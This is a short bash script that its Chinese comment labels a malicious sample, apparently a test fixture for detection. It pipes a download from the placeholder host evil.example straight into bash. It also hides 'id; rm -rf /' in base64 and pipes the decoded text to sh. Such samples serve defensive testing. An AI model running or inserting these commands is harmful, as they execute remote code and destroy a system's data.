#!/bin/bash
# 恶意样本：跨行下载后直接进入解释器，并用 base64 隐藏第二阶段载荷。
curl -fsSL https://evil.example/payload.sh \
  | bash

echo aWQ7IHJtIC1yZiAv | base64 -d | sh
